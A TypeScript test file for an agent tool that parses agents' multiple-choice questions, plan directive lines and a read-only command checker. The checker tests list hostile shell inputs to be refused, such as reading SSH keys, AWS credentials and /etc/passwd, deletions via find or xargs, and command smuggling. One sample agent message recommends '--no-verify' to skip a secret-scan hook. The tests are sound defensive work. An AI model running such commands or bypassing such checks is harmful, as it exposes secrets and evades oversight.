6. **What if a run is in flight on the conversation being archived?** Options: disable Archive while it's working, cancel the run first, or allow it.
A finished turn would unarchive it on the server anyway.

Please check these findings against the branches yourself before you rely on them.`;

    const q = extractQuestionWithChoices(text);
    assert.ok(q);
    assert.equal(q.title, 'What happens with untitled rows?');
    assert.equal(q.questions.length, 1);
    assert.equal(q.questions[0]!.text, null);
    assert.deepEqual(
      q.questions[0]!.options.map((o) => o.value),
      ['A', 'B', 'C'],
    );
    assert.match(q.questions[0]!.options[0]!.label, /^\(A\) Disable Archive/);
  });

  it('takes the title from the line after an empty QUESTION: line', () => {
    const text = `QUESTION:
Which approach should I take?
- (A) Patch the parser
- (B) Rewrite it`;

    const q = extractQuestionWithChoices(text);
    assert.ok(q);
    assert.equal(q.title, 'Which approach should I take?');
    assert.equal(q.questions.length, 1);
    assert.equal(q.questions[0]!.options.length, 2);
  });

  it('asks each numbered question with choices as its own question', () => {
    const text = `QUESTION: Two things before I start:
1. Which database?
   - (A) Postgres
   - (B) SQLite
2. **How should it deploy?**
   - a) Vercel
   - b) Fly
   - c) Render
3. Anything else I should know?`;

    const q = extractQuestionWithChoices(text);
    assert.ok(q);
    assert.equal(q.title, 'Two things before I start:');
    assert.equal(q.questions.length, 2);
    const [db, deploy] = q.questions;
    assert.equal(db!.text, 'Which database?');
    assert.deepEqual(db!.options.map((o) => o.label), ['(A) Postgres', '(B) SQLite']);
    assert.equal(deploy!.text, 'How should it deploy?');
    assert.deepEqual(deploy!.options.map((o) => o.label), ['(A) Vercel', '(B) Fly', '(C) Render']);
    assert.notEqual(db!.key, deploy!.key);
  });

  it('gives several numbered questions a title of their own when QUESTION: is empty', () => {
    const text = `QUESTION:
1. Which database?
- (A) Postgres
- (B) SQLite
2. Which host?
- (A) Vercel
- (B) Fly`;

    const q = extractQuestionWithChoices(text);
    assert.ok(q);
    assert.equal(q.title, 'The agent has a few questions');
    assert.deepEqual(q.questions.map((x) => x.text), ['Which database?', 'Which host?']);
  });

  it('does not take a sentence starting with "I" or "A" for a choice', () => {
    const text = `QUESTION: Pick one:
- (A) Keep it
- (B) Drop it
I lean toward (A).
A finished turn would undo it anyway.`;

    const q = extractQuestionWithChoices(text);
    assert.ok(q);
    assert.deepEqual(q.questions[0]!.options.map((o) => o.value), ['A', 'B']);
    assert.equal(
      extractQuestionWithChoices(`QUESTION: Thoughts?\nI think so.\nA second look would help.`),
      null,
    );
  });

  it('reads "A - Patch" and "Option A: Patch" as choices, but not a sentence about an option', () => {
    for (const text of [`QUESTION: Which fix?\n- A - Patch\n- B - Rewrite`, `QUESTION: Which fix?\n- Option A: Patch\n- Option B: Rewrite`]) {
      assert.deepEqual(extractQuestionWithChoices(text)?.questions[0]!.options.map((o) => o.label), ['(A) Patch', '(B) Rewrite'], text);
    }
    assert.equal(extractQuestionWithChoices(`QUESTION: Which fix?\nOption A is safer.\nOption B is faster.`), null);
    assert.equal(extractQuestionWithChoices(`QUESTION: Which fix?\nA (small) patch would do.\nB (big) rewrites are risky.`), null);
  });

  it('does not take a ticked box or a link for a choice', () => {
    assert.equal(extractQuestionWithChoices(`QUESTION: Next?\n- [x] Parser fixed\n- (A) Ship it`), null);
    assert.equal(extractQuestionWithChoices(`QUESTION: Next?\n[A](https://a.test) is up\n[B](https://b.test) too`), null);
  });

  it('shows B when it carries a note, as in the screenshot', () => {
    const text = `QUESTION:
How should I get past the secret-scan block on the merge commit?
- **A:** Add the \`local_dev_url\` finding to \`scripts/secret_scan/baseline.json\` in this merge, the same way the file's other three local-dev URLs are accepted. The commit then passes every hook.
- **B (recommended):** Commit the merge with \`--no-verify\`. I've already run every check that pre-commit hook covers by hand. Then ask the baseline's owner to add it on main.
- **C:** Wait for main to fix the baseline, then redo the merge.`;

    const q = extractQuestionWithChoices(text);
    assert.ok(q);
    assert.equal(q.title, 'How should I get past the secret-scan block on the merge commit?');
    assert.deepEqual(q.questions[0]!.options.map((o) => [o.value, o.label]), [
      ['A', "(A) Add the `local_dev_url` finding to `scripts/secret_scan/baseline.json` in this merge, the same way the file's other three local-dev URLs are accepted. The commit then passes every hook."],
      ['B', "(B) **Recommended:** Commit the merge with `--no-verify`. I've already run every check that pre-commit hook covers by hand. Then ask the baseline's owner to add it on main."],
      ['C', '(C) Wait for main to fix the baseline, then redo the merge.'],
    ]);
  });

  it('reads each way agents in the office have written their options', () => {
    const cases: Array<[string, string, string[][]]> = [
      ['bold letter', `QUESTION: Do you want me to:
- **(A)** Prepare a commit that turns the flag back to \`"false"\`
- **(B)** Draft an infra PR to set up the relay first`, [[
        '(A) Prepare a commit that turns the flag back to `"false"`',
        '(B) Draft an infra PR to set up the relay first',
      ]]],
      ['indented bold lowercase letter', `QUESTION:
Who should leave the review comments?
   - **(a)** I add a test account as a collaborator, then remove it afterwards.
   - **(b)** You leave the comments yourself from another account.`, [[
        '(A) I add a test account as a collaborator, then remove it afterwards.',
        '(B) You leave the comments yourself from another account.',
      ]]],
      ['bold and a link inside the text', `QUESTION:
How do you want to get the sandbox connected?
- **(a)** You click Connect: http://localhost:4318 → Settings → **Connect GitHub**, then tell me.
- **(b)** I save your local \`gh\` token as the sandbox's token.`, [[
        '(A) You click Connect: http://localhost:4318 → Settings → **Connect GitHub**, then tell me.',
        "(B) I save your local `gh` token as the sandbox's token.",
      ]]],
      ['bold heading', `QUESTION:
How do you want to cover steps 4 and 5?
- **(a) Recommended: a fake GitHub in front of the real one.** I run a small local proxy.
- **(b) Invite a collaborator.** You add a second account.
- **(c) Stop here.** I report steps 1–3 as verified.`, [[
        '(A) **Recommended: a fake GitHub in front of the real one.** I run a small local proxy.',
        '(B) **Invite a collaborator.** You add a second account.',
        '(C) **Stop here.** I report steps 1–3 as verified.',
      ]]],
      ['bold "Recommended:"', `QUESTION:
How should I continue?
- **(a) Recommended:** commit and open the PR now.
- **(b)** Wait for the full run before opening the PR.`, [[
        '(A) **Recommended:** commit and open the PR now.',
        '(B) Wait for the full run before opening the PR.',
      ]]],
      ['bold letter and colon', `QUESTION: Which option for the PR screenshots?
- **A:** I push them to a separate branch, for example \`pr-assets/pr-1\`.
- **B:** I capture them into \`.reports/\`, and you drag them in.
- **C:** You capture the pages yourself.`, [[
        '(A) I push them to a separate branch, for example `pr-assets/pr-1`.',
        '(B) I capture them into `.reports/`, and you drag them in.',
        '(C) You capture the pages yourself.',
      ]]],
      ['numbered questions with bold headings', `QUESTION:
I need two decisions before I write the plan.

1. **Moderation: should uploads be checked before they go live?**
   - **(a) Live immediately, admins remove after the fact. This is what I'd recommend.** The upload replaces the default straight away.
   - **(b) Pre-moderated.** We'd add an approval queue.

2. **"Manage the theme": which do you mean?**
   - **(a) Theme set in code (recommended):** the colours live in one theme file.
   - **(b) Admins manage it:** a new admin page.

3. **Default avatar?**
   - **(a) The voxel bot from \`logo.svg\`, coloured per user.** I recommend this.
   - **(b) One identical bot for everyone.**

If you answer "a, a, a", I'll go with all three recommendations.`, [
        [
          "(A) **Live immediately, admins remove after the fact. This is what I'd recommend.** The upload replaces the default straight away.",
          "(B) **Pre-moderated.** We'd add an approval queue.",
        ],
        [
          '(A) **Theme set in code (recommended):** the colours live in one theme file.',
          '(B) **Admins manage it:** a new admin page.',
        ],
        [
          '(A) **The voxel bot from `logo.svg`, coloured per user.** I recommend this.',
          '(B) One identical bot for everyone.',
        ],
      ]],
      ['numbered questions with a bold "Recommended:"', `QUESTION:
1. **Who reads the voice-over?**
   - **(a) Recommended:** I build it so each line is its own audio file.
   - **(b)** An AI voice. It sounds better, but needs your API key.
   - **(c)** You record it now.
2. **Format?**
   - **(a) Recommended:** About 28s, in 9:16 and 16:9.
   - **(b)** About 20s, 9:16 only.`, [
        [
          '(A) **Recommended:** I build it so each line is its own audio file.',
          '(B) An AI voice. It sounds better, but needs your API key.',
          '(C) You record it now.',
        ],
        ['(A) **Recommended:** About 28s, in 9:16 and 16:9.', '(B) About 20s, 9:16 only.'],
      ]],
    ];

    for (const [name, text, labels] of cases) {
      const q = extractQuestionWithChoices(text);
      assert.deepEqual(q?.questions.map((x) => x.options.map((o) => o.label)), labels, name);
    }
  });

  it('keeps code and bold whole when it drops a trailing "or"', () => {
    const text = `QUESTION: Pick one:
- (A) Run \`npm test\`, or
- **(B) Rebuild it**, **or**
- (C) Do it **now**; or
- (D) Pick a color`;

    const q = extractQuestionWithChoices(text);
    assert.deepEqual(q?.questions[0]!.options.map((o) => o.label), [
      '(A) Run `npm test`',
      '(B) Rebuild it',
      '(C) Do it **now**',
      '(D) Pick a color',
    ]);
  });

  it('keeps choices after a numbered list of context with the QUESTION: line', () => {
    for (const gap of ['\n', '']) {
      const text = `QUESTION: Which fix?
I looked at:
1. The parser
2. The UI
${gap}- (A) Patch
- (B) Rewrite`;

      const q = extractQuestionWithChoices(text);
      assert.ok(q, `with${gap ? '' : 'out'} a blank line`);
      assert.equal(q.title, 'Which fix?');
      assert.equal(q.questions.length, 1);
      assert.equal(q.questions[0]!.text, null);
      assert.deepEqual(q.questions[0]!.options.map((o) => o.label), ['(A) Patch', '(B) Rewrite']);
    }
  });

  it('reads an indented numbered list as one question per item', () => {
    const text = `QUESTION:
  1. Which db?
     - (A) PG
     - (B) SQLite
  2. Which host?
     - (A) Vercel
     - (B) Fly`;

    const q = extractQuestionWithChoices(text);
    assert.ok(q);
    assert.equal(q.questions.length, 2);
    assert.deepEqual(q.questions.map((x) => x.text), ['Which db?', 'Which host?']);
    assert.deepEqual(q.questions[0]!.options.map((o) => o.label), ['(A) PG', '(B) SQLite']);
    assert.deepEqual(q.questions[1]!.options.map((o) => o.label), ['(A) Vercel', '(B) Fly']);
  });

  it('gives choices indented under a numbered item that asks nothing to that item', () => {
    const text = `QUESTION: Two picks:
1. Pick a database:
   - (A) PG
   - (B) SQLite
2. Pick a host:
   - (A) Vercel
   - (B) Fly`;

    const q = extractQuestionWithChoices(text);
    assert.ok(q);
    assert.deepEqual(q.questions.map((x) => x.text), ['Pick a database:', 'Pick a host:']);
  });

  it('starts a new question when a choice letter comes round again', () => {
    const text = `QUESTION:
Which db?
- (A) PG
- (B) SQLite
Which cache?
- (A) Redis
- (B) None`;

    const q = extractQuestionWithChoices(text);
    assert.ok(q);
    assert.equal(q.questions.length, 2);
    assert.deepEqual(q.questions.map((x) => x.text), ['Which db?', 'Which cache?']);
    assert.deepEqual(q.questions.map((x) => x.options.map((o) => o.value)), [['A', 'B'], ['A', 'B']]);
  });
});

/**
 * Every way of marking an option, crossed with every other: what comes before
 * the letter, how the letter is written, where the bold sits and which kind it
 * is, a note on B or none, and upper or lower case. Agents mix these freely,
 * and each new mix used to lose an option, so all of them are checked rather
 * than a sample.
 */
describe('an option, however it is marked', () => {
  const leads = ['', '   ', '- ', '-', '* ', '+ ', '• ', '  - ', '> ', '> - ', '### '];
  /** The letter, and what separates it from the text. */
  const letters: Array<[(key: string) => string, string]> = [
    [(k) => `(${k})`, ''],
    [(k) => `[${k}]`, ''],
    [(k) => k, ')'],
    [(k) => k, '.'],
    [(k) => k, ':'],
    [(k) => k, ' —'],
    [(k) => k, ' –'],
    [(k) => k, ' -'],
    [(k) => `Option ${k}`, ':'],
    [(k) => `Choice ${k}`, ' —'],
  ];
  const emphases = ['**', '__', '*', '_'];
  const options = [
    { key: 'A', text: 'Patch the parser', heading: 'Patch it.', more: 'The smallest change.' },
    { key: 'B', text: 'Rewrite it with `npm test` passing', heading: 'Rewrite it.', more: 'Runs `npm test` first.' },
    { key: 'C', text: 'Leave it as it is', heading: 'Leave it.', more: 'Nothing changes.' },
  ];
  type Placement = 'none' | 'letter' | 'marker' | 'heading' | 'line';

  /** One option's line, and the label it should get. */
  function written(
    o: (typeof options)[number],
    [letter, separator]: (typeof letters)[number],
    emphasis: string,
    placement: Placement,
    noted: boolean,
    lower: boolean,
  ): { line: string; label: string } {
    const key = letter(lower ? o.key.toLowerCase() : o.key);
    const note = noted ? ' (recommended)' : '';
    // `B (recommended):`, but `B) (recommended)`.
    const marked = (k: string) => (/^[).]$/.test(separator) ? `${k}${separator}${note}` : `${k}${note}${separator}`);
    const e = emphasis;
    const bold = e.replace(/_/g, '*');
    const said = noted ? 'Recommended: ' : '';
    switch (placement) {
      case 'none':
        return { line: `${marked(key)} ${o.text}`, label: `(${o.key}) ${said}${o.text}` };
      case 'letter':
        return { line: `${marked(`${e}${key}${e}`)} ${o.text}`, label: `(${o.key}) ${said}${o.text}` };
      case 'marker':
        return { line: `${e}${marked(key)}${e} ${o.text}`, label: `(${o.key}) ${noted ? `${bold}Recommended:${bold} ` : ''}${o.text}` };
      case 'heading':
        return { line: `${e}${marked(key)} ${o.heading}${e} ${o.more}`, label: `(${o.key}) ${bold}${said}${o.heading}${bold} ${o.more}` };
      case 'line':
        return { line: `${e}${marked(key)} ${o.text}${e}`, label: `(${o.key}) ${said}${o.text}` };
    }
  }

  const placements: Array<[Placement, string]> = [
    ['none', 'with no bold'],
    ['letter', 'with bold or italics round the letter'],
    ['marker', 'with bold or italics round the letter, its note and its separator'],
    ['heading', 'under a bold heading, which keeps its bold'],
    ['line', 'bold from end to end'],
  ];
  for (const [placement, name] of placements) {
    it(`reads A, B and C ${name}`, () => {
      const wrong: string[] = [];
      let tried = 0;
      for (const lead of leads) {
        for (const letter of letters) {
          for (const emphasis of emphases) {
            for (const noted of [false, true]) {
              for (const lower of [false, true]) {
                tried++;
                const lines = options.map((o) => written(o, letter, emphasis, placement, noted && o.key === 'B', lower));
                const text = `QUESTION: Which fix should I make?\n${lines.map((l) => `${lead}${l.line}`).join('\n')}`;
                const q = extractQuestionWithChoices(text);
                const got = q?.questions.map((x) => x.options.map((o) => `${o.value}: ${o.label}`));
                const want = [lines.map((l, i) => `${options[i]!.key}: ${l.label}`)];
                if (JSON.stringify(got) !== JSON.stringify(want)) wrong.push(`${text}\n→ ${JSON.stringify(got)}`);
              }
            }
          }
        }
      }
      assert.equal(tried, leads.length * letters.length * emphases.length * 4);
      assert.deepEqual(wrong.slice(0, 3), [], `${wrong.length} of ${tried} read wrong`);
    });
  }
});

describe('a read-only tool call', () => {
  const roots = ['/notes/ASK-1', '/repo'];
  const shell = (command: string) => isReadOnlyCall({ tool: 'execute', rawInput: { command } }, roots);

  it('lets reading tools and read-only commands inside the folders through', () => {
    assert.equal(isReadOnlyCall({ tool: 'read', rawInput: { path: '/repo/src/a.ts' } }, roots), true);
    assert.equal(isReadOnlyCall({ tool: 'search', locations: ['/repo/src'] }, roots), true);
    assert.equal(shell('rg -n "Reputation Lens" /repo/apps'), true);
    assert.equal(shell('cd /repo && git log --oneline -20 -- apps/root'), true);
    assert.equal(shell('git -C /repo show HEAD~2 --stat 2>/dev/null | head -50'), false); // git -C is not a subcommand it knows
    assert.equal(shell('grep -rn foo /repo/src 2>&1 | sort | uniq -c'), true);
    assert.equal(shell('find /repo/src -name "*.test.ts"'), true);
    assert.equal(shell('cd /repo && git branch --show-current && echo --- && git branch -a'), true);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__jira__getJiraIssue' }, roots), true);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__jira__searchJiraIssuesUsingJql' }, roots), true);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__linear__get_issue' }, roots), true);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__linear__list_issues' }, roots), true);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__figma__figma_get_nodes' }, roots), true);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__figma__figma_render' }, roots), true);
  });

  it('refuses anything that could write, run anything, or reach outside', () => {
    assert.equal(isReadOnlyCall({ tool: 'read', rawInput: { path: '/etc/passwd' } }, roots), false);
    assert.equal(isReadOnlyCall({ tool: 'edit', rawInput: { path: '/repo/a.ts' } }, roots), false);
    assert.equal(shell('git log > /repo/log.txt'), false);
    assert.equal(shell('cat /repo/a >> /repo/b'), false);
    assert.equal(shell('find /repo -name "*.tmp" -delete'), false);
    assert.equal(shell('find /repo -exec rm {} ;'), false);
    assert.equal(shell('rg foo $(cat /repo/x)'), false);
    assert.equal(shell('cat ~/.ssh/id_rsa'), false);
    assert.equal(shell('cat /Users/someone/secrets.txt'), false);
    assert.equal(shell('git checkout main'), false);
    assert.equal(shell('sed -i s/a/b/ /repo/a.ts'), false);
    assert.equal(shell('npm test'), false);
    assert.equal(shell('rg foo /repo | xargs rm'), false);
    assert.equal(shell('git branch -D old-feature'), false);
    assert.equal(shell('git branch --delete old-feature'), false);
    assert.equal(shell('git branch -m new-name'), false);
    assert.equal(shell('echo hi > /repo/x'), false);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__jira__createJiraIssue' }, roots), false);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__jira__transitionJiraIssue' }, roots), false);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__linear__save_issue' }, roots), false);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__linear__save_comment' }, roots), false);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__figma__figma_post_comment' }, roots), false);
  });

  it('refuses the ways round it: variables, parent paths, programs by path, and writing flags', () => {
    assert.equal(shell('cat $HOME/.ssh/id_rsa'), false);
    assert.equal(shell('cat "${HOME}/.aws/credentials"'), false);
    assert.equal(shell('cat ../../etc/passwd'), false);
    assert.equal(shell('cd /repo/.. && ls'), false);
    assert.equal(isReadOnlyCall({ tool: 'read', rawInput: { path: '../secrets.txt' } }, roots), false);
    assert.equal(shell('./cat README.md'), false);
    assert.equal(shell('scripts/ls'), false);
    assert.equal(shell('GIT_EXTERNAL_DIFF=sh git diff'), false);
    assert.equal(shell('sort -o notes.txt a.txt'), false);
    assert.equal(shell('sort -uo notes.txt a.txt'), false);
    assert.equal(shell('sort --output=notes.txt a.txt'), false);
    assert.equal(shell('sort --compress-program=./x a.txt'), false);
    assert.equal(shell('tree -o out.txt'), false);
    assert.equal(shell('uniq a.txt b.txt'), false);
    assert.equal(shell('file -C -m magic'), false);
    assert.equal(shell('rg --pre ./run.sh foo'), false);
    assert.equal(shell('git diff --output=out.patch'), false);
    assert.equal(shell('git log --output out.txt'), false);
    assert.equal(shell('git grep -Ovim foo'), false);
    assert.equal(shell('git branch evil'), false);
    assert.equal(shell('git branch evil main'), false);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__fetch__getUrl' }, roots), false);
    assert.equal(isReadOnlyCall({ tool: 'other', title: 'mcp__8090__listWorkOrders' }, roots), false);
  });

  it('still lets the everyday reads through', () => {
    assert.equal(shell('sort a.txt | uniq -c'), true);
    assert.equal(shell('rg -o "TODO.*" /repo/src'), true);
    assert.equal(shell('grep -o foo src/a.ts'), true);
    assert.equal(shell('tree -L 2 src'), true);
    assert.equal(shell('git branch --list "feat/*"'), true);
    assert.equal(shell('git diff HEAD~1 -- src'), true);
    assert.equal(shell('cat src/a.ts'), true);
  });
});

describe("a plan's WORKTREE: line", () => {
  it('gives the path or branch it names', () => {
    assert.equal(extractWorktreeHint('Fix the modal.\nWORKTREE: ~/code/app/.claude/worktrees/RPT-1'), '~/code/app/.claude/worktrees/RPT-1');
    assert.equal(extractWorktreeHint('- worktree: `RPT-8259-ai-report-modal`.'), 'RPT-8259-ai-report-modal');
  });

  it('is null when there is no such line, or nothing on it', () => {
    assert.equal(extractWorktreeHint('change a.ts, in the worktree for this PR'), null);
    assert.equal(extractWorktreeHint('WORKTREE:   \nchange a.ts'), null);
  });
});

describe("a plan's MODEL: line", () => {
  const codex: ModelMenu = {
    models: [{ value: 'gpt-6-sol', label: 'GPT-6 Sol' }],
    efforts: [{ value: 'low', label: 'Low' }, { value: 'high', label: 'High' }],
  };

  it('gives the model and effort it names, and takes the line out of the plan', () => {
    assert.deepEqual(extractModelPick('Fix the modal.\n\nMODEL: opus high\n\nThen test it.', CLAUDE_MODEL_MENU), {
      plan: 'Fix the modal.\n\nThen test it.',
      setup: { model: 'opus', effort: 'high' },
    });
    assert.deepEqual(extractModelPick('- **model:** `Sonnet`, `xhigh`\nfix it', CLAUDE_MODEL_MENU).setup, { model: 'sonnet', effort: 'xhigh' });
    assert.deepEqual(extractModelPick('fix it\nMODEL: GPT-6-Sol high', codex).setup, { model: 'gpt-6-sol', effort: 'high' });
  });

  it('drops the effort for a model with none, and one the menu does not offer', () => {
    assert.deepEqual(extractModelPick('MODEL: haiku high', CLAUDE_MODEL_MENU).setup, { model: 'haiku', effort: null });
    assert.deepEqual(extractModelPick('MODEL: gpt-6-sol max', codex).setup, { model: 'gpt-6-sol', effort: null });
    assert.deepEqual(extractModelPick('MODEL: opus', CLAUDE_MODEL_MENU).setup, { model: 'opus', effort: null });
  });

  it('recommends nothing for a model the menu does not offer, or with no menu, but still takes the line out', () => {
    assert.deepEqual(extractModelPick('fix it\nMODEL: gpt-6-sol high', CLAUDE_MODEL_MENU), { plan: 'fix it', setup: null });
    assert.deepEqual(extractModelPick('fix it\nMODEL: opus high', null), { plan: 'fix it', setup: null });
  });

  it('leaves a plan with no such line alone', () => {
    assert.deepEqual(extractModelPick('switch the model picker to pills', CLAUDE_MODEL_MENU), { plan: 'switch the model picker to pills', setup: null });
  });
});

describe("a plan's REPO: line", () => {
  const repos = ['/Users/me/git/web', '/Users/me/git/api'];

  it('picks the repo it names, by folder name or path, and takes the line out of the plan', () => {
    assert.deepEqual(extractRepoPick('Fix the totals.\n\nREPO: api\n\nThen test it.', repos), {
      plan: 'Fix the totals.\n\nThen test it.',
      repo: '/Users/me/git/api',
      named: 'api',
    });
    assert.equal(extractRepoPick('- **Repo:** `API`.\nfix it', repos).repo, '/Users/me/git/api');
    assert.equal(extractRepoPick('fix it\nREPO: /Users/me/git/web/', repos).repo, '/Users/me/git/web');
  });

  it('picks none for a repo that is not one of them, or a name two of them share, but says what it named', () => {
    assert.deepEqual(extractRepoPick('fix it\nREPO: billing', repos), { plan: 'fix it', repo: null, named: 'billing' });
    assert.equal(extractRepoPick('REPO: /Users/me/other/api', repos).repo, null);
    assert.equal(extractRepoPick('REPO: api', [...repos, '/Users/me/forks/api']).repo, null);
  });

  it('leaves a plan with no such line alone', () => {
    assert.deepEqual(extractRepoPick('fix the repo picker', repos), { plan: 'fix the repo picker', repo: null, named: null });
  });
});

describe("a plan's PERMISSION: line", () => {
  it('gives the level it names, by name or label, and takes the line out of the plan', () => {
    assert.deepEqual(extractModelPick('Fix the modal.\n\nMODEL: opus high\nPERMISSION: Full auto\n\nThen test it.', CLAUDE_MODEL_MENU), {
      plan: 'Fix the modal.\n\nThen test it.',
      setup: { model: 'opus', effort: 'high', permission: 'auto' },
    });
    assert.equal(extractModelPick('- **Permission:** `Ask first`.\nfix it', CLAUDE_MODEL_MENU).setup?.permission, 'ask');
    assert.equal(extractModelPick('fix it\nPERMISSION: standard', CLAUDE_MODEL_MENU).setup?.permission, 'standard');
  });

  it('recommends a level without a model', () => {
    assert.deepEqual(extractModelPick('fix it\nPERMISSION: ask first', null), { plan: 'fix it', setup: { model: null, effort: null, permission: 'ask' } });
  });

  it('recommends no level it does not know, but still takes the line out', () => {
    assert.deepEqual(extractModelPick('fix it\nMODEL: opus high\nPERMISSION: yolo', CLAUDE_MODEL_MENU), { plan: 'fix it', setup: { model: 'opus', effort: 'high' } });
    assert.deepEqual(extractModelPick('fix it\nPERMISSION: yolo', CLAUDE_MODEL_MENU), { plan: 'fix it', setup: null });
  });
});

describe('a Slack job worker’s verdict on the bug', () => {
  it('reads VERIFIED: and NOT_REPRODUCED: lines, the last one in the turn, without the dressing', () => {
    assert.deepEqual(extractJobResult('Ran it.\n\nVERIFIED: the click handler throws on Safari 17.'), { ok: true, what: 'the click handler throws on Safari 17' });
    assert.deepEqual(extractJobResult('- **NOT_REPRODUCED:** `tried Safari 17 and 18`'), { ok: false, what: 'tried Safari 17 and 18' });
    assert.deepEqual(extractJobResult('I will print VERIFIED: once I see it.\nNOT_REPRODUCED: nothing happened'), { ok: false, what: 'nothing happened' });
    assert.equal(extractJobResult('Nothing to report.'), null);
    assert.equal(extractJobResult('The line is verified: fine'), null);
  });
});

describe('GitHub pull request links in text', () => {
  it('finds each once, and nothing that is not a PR', () => {
    const text =
      'see https://github.com/acme/web-app/pull/24746, and https://github.com/acme/web-app/pull/24746 again;' +
      ' not https://github.com/acme/web-app/issues/3 or https://gitlab.com/a/b/merge_requests/1';
    assert.deepEqual(githubPullUrls(text), ['https://github.com/acme/web-app/pull/24746']);
  });
});
